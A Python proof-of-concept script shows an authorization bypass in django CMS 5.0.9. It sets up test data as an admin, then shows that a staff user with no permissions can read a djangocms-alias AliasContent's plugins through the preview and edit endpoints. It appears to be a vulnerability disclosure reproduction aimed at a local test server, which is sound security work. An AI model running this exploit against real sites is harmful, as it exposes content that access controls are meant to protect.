#!/usr/bin/env python3
"""django CMS 5.0.9: incomplete fix for GHSA-8qj2-c6q4-f399.
The structure endpoint now checks view permission for non-PageContent objects,
but the sibling preview/edit endpoints (render_object_endpoint) do not, so a
staff user with no permissions reads a djangocms-alias AliasContent's plugins.
usage: python3 -I proof.py http://127.0.0.1:8000"""
import sys, re, uuid, html, urllib.request, urllib.parse, urllib.error, http.cookiejar
from html.parser import HTMLParser

BASE = (sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:8000").rstrip("/")
ADMIN_USER, PW = "siteadmin", "Local-test-only-0001!"
TAG = uuid.uuid4().hex[:10]
MARKER = "ALIAS-SECRET-" + TAG

def fail(msg):
    print("FAIL:", msg); sys.exit(1)

class Client:
    def __init__(self):
        self.cj = http.cookiejar.CookieJar()
        self.o = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(self.cj))
    def csrf(self):
        for c in self.cj:
            if c.name == "csrftoken": return c.value
        return ""
    def req(self, path, data=None):
        url = path if path.startswith("http") else BASE + path
        hdr = {"Referer": url}
        if data is not None:
            data = list(data.items()) if isinstance(data, dict) else [tuple(x) for x in data]
            data = urllib.parse.urlencode(data).encode()
            hdr["X-CSRFToken"] = self.csrf()
        try:
            r = self.o.open(urllib.request.Request(url, data, headers=hdr), timeout=60)
            return r.status, r.geturl(), r.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as e:
            return e.code, url, e.read().decode("utf-8", "replace")
    def login(self, user, pw):
        s, u, b = self.req("/en/admin/login/")
        tok = re.search(r'name="csrfmiddlewaretoken" value="([^"]+)"', b)
        if not tok: fail("no login form")
        s, u, b = self.req("/en/admin/login/?next=/en/admin/", {"csrfmiddlewaretoken": tok.group(1),
                         "username": user, "password": pw, "next": "/en/admin/"})
        if "/login/" in u: fail("login failed for " + user)

class FormParser(HTMLParser):
    """collect fields of the form with id/attribute matching, default: first POST form with csrf"""
    def __init__(self):
        super().__init__(); self.forms = []; self.cur = None; self.sel = None; self.ta = None
    def handle_starttag(self, tag, a):
        a = dict(a)
        if tag == "form": self.cur = {"attrs": a, "fields": []}; self.forms.append(self.cur)
        if self.cur is None: return
        if tag == "input":
            t = a.get("type", "text")
            if not a.get("name") or t in ("submit", "button", "file"): return
            if t in ("checkbox", "radio") and "checked" not in a: return
            self.cur["fields"].append([a["name"], a.get("value", "on" if t == "checkbox" else "")])
        elif tag == "select" and a.get("name"):
            self.sel = [a["name"], None, "multiple" in a]; self.selfirst = None
        elif tag == "option" and self.sel:
            if self.selfirst is None: self.selfirst = a.get("value", "")
            if "selected" in a: self.cur["fields"].append([self.sel[0], a.get("value", "")]); self.sel[1] = True
        elif tag == "textarea" and a.get("name"):
            self.ta = [a["name"], ""]
    def handle_endtag(self, tag):
        if tag == "select" and self.sel:
            if not self.sel[1] and not self.sel[2] and self.selfirst is not None:
                self.cur["fields"].append([self.sel[0], self.selfirst])
            self.sel = None
        if tag == "textarea" and self.ta: self.cur["fields"].append(self.ta); self.ta = None
        if tag == "form": self.cur = None
    def handle_data(self, d):
        if self.ta is not None: self.ta[1] += d

def form_fields(body):
    p = FormParser(); p.feed(body)
    cands = [f for f in p.forms if any(n == "csrfmiddlewaretoken" for n, _ in f["fields"])]
    if not cands: fail("no form found")
    f = max(cands, key=lambda f: len(f["fields"]))
    return [[n, html.unescape(v)] for n, v in f["fields"]]

def setf(fields, name, value):
    fields[:] = [f for f in fields if f[0] != name] + [[name, value]]

# ---------- setup as superuser (only to create test data) ----------
admin = Client(); admin.login(ADMIN_USER, PW)

# 1. a fresh staff user with no permissions at all
low = "lowstaff_" + TAG
s, u, b = admin.req("/en/admin/auth/user/add/")
f = form_fields(b)
for k, v in (("username", low), ("password1", PW), ("password2", PW), ("usable_password", "true")):
    setf(f, k, v)
s, u, b = admin.req("/en/admin/auth/user/add/", f)
m = re.search(r"/auth/user/(\d+)/change/", u)
if not m: fail("could not create user")
uid = m.group(1)
s, u, b = admin.req(f"/en/admin/auth/user/{uid}/change/")
f = form_fields(b); setf(f, "is_staff", "on")
f = [x for x in f if x[0] not in ("is_superuser", "groups", "user_permissions")]
s, u, b = admin.req(f"/en/admin/auth/user/{uid}/change/", f)
if s != 200 or f"/{uid}/change/" in u: fail("could not make user staff")

# 2. alias category + alias
s, u, b = admin.req("/en/admin/djangocms_alias/category/add/?language=en")
f = form_fields(b); setf(f, "name", "Cat " + TAG)
s, u, b = admin.req("/en/admin/djangocms_alias/category/add/?language=en", f)
s, u, b = admin.req("/en/admin/djangocms_alias/category/?q=" + TAG)
m = re.search(r"/djangocms_alias/category/(\d+)/change/", b)
if not m: fail("could not create category")
cat = m.group(1)
s, u, b = admin.req("/en/admin/djangocms_alias/alias/add/?language=en")
f = form_fields(b)
setf(f, "content__name", "Private alias " + TAG); setf(f, "category", cat)
setf(f, "content__language", "en"); setf(f, "site", "")
s, u, b = admin.req("/en/admin/djangocms_alias/alias/add/?language=en", f)
s, u, b = admin.req("/en/admin/djangocms_alias/alias/?language=en&q=" + TAG)
m = re.search(r"/admin/cms/placeholder/object/(\d+)/preview/(\d+)/", b)
if not m: fail("could not create alias / find its preview link")
ct, oid = m.groups()
OBJ = f"/en/admin/cms/placeholder/object/{ct}"
s, u, b = admin.req(f"{OBJ}/structure/{oid}/")
m = re.search(r'"placeholder_id": "(\d+)"', b)
if not m: fail("no placeholder for alias content")
ph = m.group(1)

# 3. a Note plugin holding the secret marker
q = urllib.parse.urlencode({"placeholder_id": ph, "plugin_type": "NotePlugin", "plugin_language": "en", "plugin_position": 1})
s, u, b = admin.req("/en/admin/cms/placeholder/add-plugin/?" + q)
f = form_fields(b); setf(f, "body", MARKER)
s, u, b = admin.req("/en/admin/cms/placeholder/add-plugin/?" + q, f)
s, u, b = admin.req(f"{OBJ}/preview/{oid}/")
if MARKER not in b: fail("setup: marker not visible to superuser")
print(f"setup ok: user {low}, AliasContent ct={ct} id={oid}, placeholder {ph}")

# ---------- low-privileged staff user ----------
lo = Client(); lo.login(low, PW)

# control: the permission rules deny this user the alias
s1, _, b1 = lo.req(f"{OBJ}/structure/{oid}/")
s2, _, b2 = lo.req(f"/en/admin/djangocms_alias/alias/?language=en&q={TAG}")
print(f"control: structure endpoint -> {s1}, alias admin changelist -> {s2}")
if s1 != 404 or MARKER in b1 or s2 not in (403, 302) or MARKER in b2:
    fail("control did not hold (permission rule not enforced as expected)")

# gap: sibling preview / edit endpoints of the same object
leaked = []
for ep in ("preview", "edit"):
    s, u, b = lo.req(f"{OBJ}/{ep}/{oid}/")
    hit = MARKER in b
    print(f"gap: {ep} endpoint -> {s}, marker disclosed: {hit}")
    if s == 200 and hit: leaked.append(ep)
if not leaked: fail("gap not reproduced")
print("PROOF: OK")
sys.exit(0)
